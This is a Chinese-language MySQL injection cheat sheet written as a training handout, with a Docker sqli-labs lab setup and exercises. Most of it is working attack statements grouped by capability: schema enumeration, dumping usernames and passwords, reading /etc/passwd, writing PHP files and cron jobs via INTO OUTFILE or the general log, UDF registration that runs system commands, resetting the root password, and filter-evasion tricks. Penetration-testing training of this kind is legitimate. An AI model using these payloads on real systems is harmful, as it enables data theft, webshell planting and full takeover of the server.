MySQL 注入速查
========================================

本节导学
----------------------------------------
这是一页讲义化的速查。它不按"函数名"排列，而按你能拿到的能力排列：取信息、读文件、写文件、提权、绕过。这样排的原因很实际——一次注入能走多远，只取决于两个条件：账号有什么权限，以及服务器给了多少自由度。先判断能力边界，再挑语句，比背一长串函数快得多。

原理
----------------------------------------
MySQL 把"权限"和"能力"绑在一起：``FILE`` 权限决定能不能读写文件，``PROCESS`` 决定能不能看别的会话，``SUPER`` 决定能不能改全局变量。注入点上拿到的账号通常是应用连接池账号，它的权限就是你的天花板。类比：你混进了机房，但能开哪几扇门取决于你手里那把工牌，而不是你会不会撬锁。

因果链：注入成立 → 拿到当前账号与库名 → 用 ``information_schema`` 摸清数据 → 看 ``secure_file_priv`` 与目录权限决定能否落文件 → 有 ``FILE`` 就考虑写文件或 UDF 提权。每一环都有前提，缺一个前提，对应那组语句就整组失效。

术语表
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- ``load_file`` 读文件函数，返回文件内容，失败返回 NULL。
- ``INTO OUTFILE`` 写文件，逐行追加换行并转义换行符，适合写文本。
- ``INTO DUMPFILE`` 写文件，原样写入单行内容，适合二进制，且不覆盖已有文件。
- ``UDF`` 用户自定义函数，动态库注册进 MySQL 后可用 SQL 调用系统命令。
- ``secure_file_priv`` 服务端变量，限定 ``load_file`` 与 ``OUTFILE`` 能用哪些目录。

分类与判断
----------------------------------------
五组能力各有一句判据：

- 取信息：能执行 ``SELECT`` 且结果或报错能回到眼前，这是默认能力。
- 读文件：``@@secure_file_priv`` 为空或包含目标目录，且账号有 ``FILE``。
- 写文件：目录可写且 ``secure_file_priv`` 允许，且知道绝对路径。
- 提权：账号有 ``FILE`` 与足够权限，或能写 ``mysql`` 库、能落 UDF。
- 绕过：目标存在关键字过滤，需要用等价写法替换。

前置知识速查
----------------------------------------
元数据表。所有库、表、列都在这里，缺它就只能猜名字：

::

    information_schema.schemata   -- 所有库
    information_schema.tables     -- 所有表
    information_schema.columns    -- 所有列

系统变量。用 ``@@`` 前缀读，判断能力边界的第一手依据：

::

    SELECT @@version, @@datadir, @@secure_file_priv, @@plugin_dir

注释。截断后半句，或在关键字之间插桩：

::

    -- 后面必须跟空格   #   /*...*/   /*!50000...*/

字符串与编码。被过滤引号时，用十六进制或 ``char`` 造字符串：

::

    SELECT 0x414243        -- 返回 ABC
    SELECT char(65,66,67)  -- 返回 ABC

行拼接。把多行压成一行，便于一次取出：

::

    SELECT group_concat(username,0x3a,password) FROM users

权限查询。判断还能走多远，这一条比语法更重要：

::

    SELECT user(), current_user()
    SHOW GRANTS FOR CURRENT_USER()

环境准备
----------------------------------------
用容器起一个可控的 MySQL，方便对照"有权限/无权限"的差别：

::

    docker run -d --name mysql-lab -p PORT:3306 -e MYSQL_ROOT_PASSWORD=pass mysql:5.7
    docker exec -it mysql-lab mysql -uroot -ppass

配套 sqli-labs 用于把语句放进真实注入点里验证：

::

    docker run -d --name sqli-labs -p PORT:80 acgpiano/sqli-labs

要练文件读写，起容器时把白名单放开，否则 ``load_file`` 一律返回 NULL：

::

    docker run -d --name mysql-lab -p PORT:3306 -e MYSQL_ROOT_PASSWORD=pass \
      mysql:5.7 --secure-file-priv=""

分步实操
----------------------------------------
Step 1：取信息
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
先拿版本与身份，再逐层枚举。每条都标了前提。

- ``SELECT @@version`` 版本号；无前提，任何账号可执行。
- ``SELECT database(), user(), @@datadir`` 当前库、当前账号、数据目录；无前提。
- ``SELECT schema_name FROM information_schema.schemata`` 列出所有库；无前提。
- ``SELECT table_name FROM information_schema.tables WHERE table_schema=database()`` 当前库的表；需要当前库非空。
- ``SELECT column_name FROM information_schema.columns WHERE table_name='users'`` 指定表的列；表名必须存在。
- ``SELECT group_concat(username,0x3a,password) FROM users`` 一次取账号与口令；需要知道表名与列名。
- ``SELECT @@hostname, @@port, @@basedir`` 主机名、端口、安装目录；无前提，便于判断是否 docker 环境。
- ``SELECT @@secure_file_priv`` 文件读写白名单目录；无前提，决定后两组语句能否用。
- ``SELECT count(*) FROM mysql.user`` 探测能否读系统库；需要较高权限，失败即说明账号受限。

应看到：库名、表名、列名逐层出现；``group_concat`` 结果是逗号分隔的一行，``0x3a`` 就是冒号分隔符。

Step 2：读文件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
前提统一为：账号有 ``FILE`` 权限，且目标文件在 ``secure_file_priv`` 允许的目录内。

- ``SELECT load_file('/etc/passwd')`` 读系统文件；需要 ``FILE`` 且白名单允许。
- ``SELECT load_file(0x2f6574632f706173737764)`` 同上，用十六进制避开引号过滤。
- ``SELECT load_file('/var/lib/mysql/DB/TABLE.MYD')`` 直接读表数据文件；需要 ``@@datadir`` 已知。
- ``SELECT load_file('/etc/hosts')`` 读一个小文件当对照；用来区分"路径写错"与"权限不够"。
- ``SELECT user,authentication_string FROM mysql.user`` 读账号表；需要能读 ``mysql`` 库。
- ``SHOW VARIABLES LIKE 'secure_file_priv'`` 确认白名单；无前提，但 ``SHOW`` 常被过滤，可换 ``SELECT @@secure_file_priv``。
- ``SELECT @@plugin_dir`` UDF 目录位置；无前提，为提权做准备。

应看到：内容作为单行字符串返回。返回 ``NULL`` 通常不是语法问题，而是权限或路径不对。

Step 3：写文件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
前提统一为：``FILE`` 权限 + 目录可写 + 白名单允许 + 知道绝对路径，四者缺一不可。

- ``UNION SELECT 1,2,'<?php echo 1;?>' INTO OUTFILE '/var/www/html/x.php'`` 落一个最小文件验证可写；需要站点目录可写。
- ``UNION SELECT 1,2,'...' INTO DUMPFILE '/var/www/html/x.php'`` 同上，不追加换行、不转义，适合二进制；文件必须不存在。
- ``SHOW VARIABLES LIKE '%general%'`` 看日志开关与路径；需要较高权限才能改。
- ``SET GLOBAL general_log='on'`` 打开通用日志；需要 ``SUPER``。
- ``SET GLOBAL general_log_file='/var/www/html/x.php'`` 把日志指向可访问路径。
- ``SELECT '<?php echo 1;?>'`` 让语句本身写进日志文件；配合上一条使用，改完记得恢复路径并关闭。
- ``SELECT ... INTO OUTFILE '/var/spool/cron/root'`` 定时任务写入；仅 Linux 且目录可写时可用。

应看到：``OUTFILE`` 报 ``File exists`` 说明路径已存在，换名即可；报 ``Can't create file`` 说明目录不可写或白名单拦截。

Step 4：提权
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
这组的共同前提是有 ``FILE``，并且能写到系统会执行的位置。

- ``SELECT @@plugin_dir`` 拿 UDF 目录；无前提。
- ``CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so'`` 注册 UDF；需要已把库文件写进 plugin 目录。
- ``SELECT sys_eval('id')`` 通过 UDF 执行系统命令；需要上一条成功。
- ``UPDATE mysql.user SET authentication_string=PASSWORD('x') WHERE user='root'`` 改口令；需要能写 ``mysql`` 库。
- ``INSERT INTO mysql.user(Host,User) VALUES('localhost','t')`` 加账号；列结构随版本变化，5.7 之后需同时给认证字段。
- ``FLUSH PRIVILEGES`` 使权限变更生效；常与上两条配合。
- ``SELECT ... INTO OUTFILE '/etc/cron.d/x'`` 用计划任务落地；需要 root 运行且目录可写。

应看到：UDF 注册成功返回空、``sys_eval`` 返回命令输出；权限不足时统一报 ``Access denied``。

Step 5：绕过
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
按"被什么挡住"选一条，不要叠着用。

- ``/**/`` 替代空格：``union/**/select`` ；空格被过滤时首选。
- ``/*!50000union*/`` 内联注释：只有 MySQL 会解析，可绕过按关键字匹配的规则。
- ``UnIoN SeLeCt`` 大小写混写：针对区分大小写的黑名单。
- ``ununionion`` 关键字双写：针对只替换一次的过滤器。
- ``char(117,115,101,114)`` 或 ``0x75736572`` 代替 ``'user'``：引号被过滤时用。
- ``&&`` ``||`` 替代 ``and`` ``or``，``like`` 替代 ``=``：运算符被过滤时用。
- ``mid`` ``left`` ``ord`` ``hex`` 替代 ``substr`` ``ascii``：函数名被过滤时用。
- 换行 ``%0a``、制表 ``%09`` 替代空格：WAF 按 ``%20`` 匹配时有效。

应看到：替换后报错消失且条件仍生效。若替换前后都报同样的语法错，说明过滤点不在你以为的位置，回到 ``sql/fuzz`` 的 Step 3 重判。

验证与判读
----------------------------------------
判断一条语句是否真的执行：先用 ``SELECT 1`` 确认通道可用，再把结果换成 ``SELECT @@version`` 这类必然有值的表达式。若两者都正常而目标语句返回空，问题在权限或路径，不在语法。

失败时先查三件事：账号权限（``SELECT user()`` 与 ``SHOW GRANTS``）；``secure_file_priv`` 是否限定了目录；语句是否被应用截断（``group_concat`` 与 ``INTO OUTFILE`` 都容易被长度限制切掉）。

常见坑
----------------------------------------
- 以为 ``load_file`` 失败就是没权限：路径写错、白名单限制都会返回空。
- 用 ``OUTFILE`` 覆盖已有文件：MySQL 直接拒绝，需先删或换名。
- 忘记 ``secure_file_priv`` 是全局设置：只在服务端改，注入点改不了。
- 混用 5.7 与 8.0 的语法：``PASSWORD()`` 在 8.0 已被移除，改口令语句写法不同。
- 把 ``NULL`` 当成语句失败：``load_file`` 返回 NULL 只是没读到，语法本身可能是对的。

练习
----------------------------------------
1. 用三条语句分别拿到当前库名、当前账号、数据目录。
2. 在容器里创建 ``FILE`` 受限账号，验证 ``load_file`` 的失败表现，并写出判据。
3. 用十六进制字符串替换一条含引号的 payload，验证结果一致。
4. 综合题：给定只过滤 ``union`` 与空格的环境，用内联注释与十六进制写出可用的取表名语句。

小结
----------------------------------------
五组能力的天花板由账号权限与 ``secure_file_priv`` 决定；先判能力，再选语句；绕过只替换被挡的那一处。

参考链接
----------------------------------------
- `MySQL 8.0 Reference Manual <https://dev.mysql.com/doc/refman/8.0/en/>`_
- `MySQL: Secure File Priv <https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html>`_
- `PayloadsAllTheThings: SQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_
